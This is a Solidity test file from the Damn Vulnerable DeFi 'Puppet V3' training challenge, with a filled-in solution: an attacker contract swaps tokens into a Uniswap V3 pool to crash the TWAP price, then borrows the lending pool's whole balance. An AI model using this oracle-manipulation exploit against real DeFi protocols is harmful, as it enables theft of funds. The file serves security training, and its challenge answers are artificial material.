// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {IUniswapV3Factory} from "@uniswap/v3-core/contracts/interfaces/IUniswapV3Factory.sol";
import {IUniswapV3Pool} from "@uniswap/v3-core/contracts/interfaces/IUniswapV3Pool.sol";
import {WETH} from "solmate/tokens/WETH.sol";
import {FixedPointMathLib} from "solmate/utils/FixedPointMathLib.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {INonfungiblePositionManager} from "../../src/puppet-v3/INonfungiblePositionManager.sol";
import {PuppetV3Pool} from "../../src/puppet-v3/PuppetV3Pool.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {TickMath} from "@uniswap/v3-core/contracts/libraries/TickMath.sol";


contract PuppetV3Challenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant UNISWAP_INITIAL_TOKEN_LIQUIDITY = 100e18;
    uint256 constant UNISWAP_INITIAL_WETH_LIQUIDITY = 100e18;
    uint256 constant PLAYER_INITIAL_TOKEN_BALANCE = 110e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 1e18;
    uint256 constant LENDING_POOL_INITIAL_TOKEN_BALANCE = 1_000_000e18;
    uint24 constant FEE = 3000;

    IUniswapV3Factory uniswapFactory = IUniswapV3Factory(0x1F98431c8aD98523631AE4a59f267346ea31F984);
    INonfungiblePositionManager positionManager =
        INonfungiblePositionManager(payable(0xC36442b4a4522E871399CD717aBDD847Ab11FE88));
    WETH weth = WETH(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));
    DamnValuableToken token;
    PuppetV3Pool lendingPool;

    uint256 initialBlockTimestamp;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        // Fork from mainnet state at specific block
        vm.createSelectFork((vm.envString("MAINNET_FORKING_URL")), 15450164);

        startHoax(deployer);

        // Set player's initial balance
        deal(player, PLAYER_INITIAL_ETH_BALANCE);

        // Deployer wraps ETH in WETH
        weth.deposit{value: UNISWAP_INITIAL_WETH_LIQUIDITY}();

        // Deploy DVT token. This is the token to be traded against WETH in the Uniswap v3 pool.
        token = new DamnValuableToken();

        // Create Uniswap v3 pool
        bool isWethFirst = address(weth) < address(token);
        address token0 = isWethFirst ? address(weth) : address(token);
        address token1 = isWethFirst ? address(token) : address(weth);
        positionManager.createAndInitializePoolIfNecessary({
            token0: token0,
            token1: token1,
            fee: FEE,
            sqrtPriceX96: _encodePriceSqrt(1, 1)
        });

        IUniswapV3Pool uniswapPool = IUniswapV3Pool(uniswapFactory.getPool(address(weth), address(token), FEE));
        uniswapPool.increaseObservationCardinalityNext(40);

        // Deployer adds liquidity at current price to Uniswap V3 exchange
        weth.approve(address(positionManager), type(uint256).max);
        token.approve(address(positionManager), type(uint256).max);
        positionManager.mint(
            INonfungiblePositionManager.MintParams({
                token0: token0,
                token1: token1,
                tickLower: -60,
                tickUpper: 60,
                fee: FEE,
                recipient: deployer,
                amount0Desired: UNISWAP_INITIAL_WETH_LIQUIDITY,
                amount1Desired: UNISWAP_INITIAL_TOKEN_LIQUIDITY,
                amount0Min: 0,
                amount1Min: 0,
                deadline: block.timestamp
            })
        );

        // Deploy the lending pool
        lendingPool = new PuppetV3Pool(weth, token, uniswapPool);

        // Setup initial token balances of lending pool and player
        token.transfer(player, PLAYER_INITIAL_TOKEN_BALANCE);
        token.transfer(address(lendingPool), LENDING_POOL_INITIAL_TOKEN_BALANCE);

        // Some time passes
        skip(3 days);

        initialBlockTimestamp = block.timestamp;

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
        assertGt(initialBlockTimestamp, 0);
        assertEq(token.balanceOf(player), PLAYER_INITIAL_TOKEN_BALANCE);
        assertEq(token.balanceOf(address(lendingPool)), LENDING_POOL_INITIAL_TOKEN_BALANCE);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_puppetV3() public checkSolvedByPlayer {
        IUniswapV3Pool uniswapPool = IUniswapV3Pool(uniswapFactory.getPool(address(weth), address(token), FEE));
        // deploy attacker contract
        PuppetV3Attacker attacker = new PuppetV3Attacker(
            token,
            lendingPool,
            weth,
            uniswapPool, recovery
        );

        // check if token is token0
        uint160 sqrtPriceLimitX96;
        bool isdvtToken0 = (uniswapPool.token0() == address(token));
        bool zeroForOne = isdvtToken0;       
        
        // approve attacker take the mondy from player
        token.approve(address(attacker),PLAYER_INITIAL_TOKEN_BALANCE);
        weth.approve(address(attacker),PLAYER_INITIAL_ETH_BALANCE);

        // run the attack

        attacker.run(-110e18,zeroForOne);


        
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        assertLt(block.timestamp - initialBlockTimestamp, 115, "Too much time passed");
        assertEq(token.balanceOf(address(lendingPool)), 0, "Lending pool still has tokens");
        assertEq(token.balanceOf(recovery), LENDING_POOL_INITIAL_TOKEN_BALANCE, "Not enough tokens in recovery account");
    }

    function _encodePriceSqrt(uint256 reserve1, uint256 reserve0) private pure returns (uint160) {
        return uint160(FixedPointMathLib.sqrt((reserve1 * 2 ** 96 * 2 ** 96) / reserve0));
    }

}



contract PuppetV3Attacker is Test{
    DamnValuableToken dvt;
    PuppetV3Pool lendingPool;
    WETH weth;
    IUniswapV3Pool uniswapPool;
    address immutable Owner;
    address immutable recovery;
    uint256 constant LENDING_POOL_INITIAL_TOKEN_BALANCE = 1_000_000e18;
    constructor(DamnValuableToken _token, PuppetV3Pool _lendingPool, WETH _weth, IUniswapV3Pool _uniswapPool, address _recovery) {
        dvt = _token;
        lendingPool = _lendingPool;
        weth = _weth;
        uniswapPool = _uniswapPool;
        Owner = msg.sender;
        recovery = _recovery;

    }

    function run(int256 amountSpecified, bool zeroForOne) external {
        // transfer the token to the attacker
        dvt.transferFrom(msg.sender, address(this), dvt.balanceOf(msg.sender));
        weth.transferFrom(msg.sender, address(this), weth.balanceOf(msg.sender));
        // 1. swap all the token in to the uniswapV3 pool to push the price out of range
        // get who is token 0 and who is token 1
        // set no limit
        uint160 sqrtPriceLimitX96 = zeroForOne 
        ? TickMath.MIN_SQRT_RATIO + 1 
        : TickMath.MAX_SQRT_RATIO - 1;
        uniswapPool.swap(address(this), zeroForOne, amountSpecified, sqrtPriceLimitX96,"");
        
        // 2. skip the time almost 115, to make the price stay for some time 
        skip(114);
        // 3. borrow the token from the lending pool
        weth.approve(address(lendingPool), weth.balanceOf(address(this)));
        lendingPool.borrow(dvt.balanceOf(address(lendingPool)));
        // 4. send the borrowed Token all to recovery 
        dvt.transfer(recovery, LENDING_POOL_INITIAL_TOKEN_BALANCE );
    }

    // @inheritdoc IUniswapV3SwapCallback 
    // need this function to pay the other amount back to the uniswapV3 pool
    function uniswapV3SwapCallback(  int256 amount0Delta, int256 amount1Delta,bytes calldata _data) external {
        if(amount0Delta > 0) {
            IERC20(uniswapPool.token0()).transfer(address(uniswapPool), uint256(amount0Delta));
        }else if(amount1Delta > 0) {
            IERC20(uniswapPool.token1()).transfer(address(uniswapPool), uint256(amount1Delta));
        }

    }

}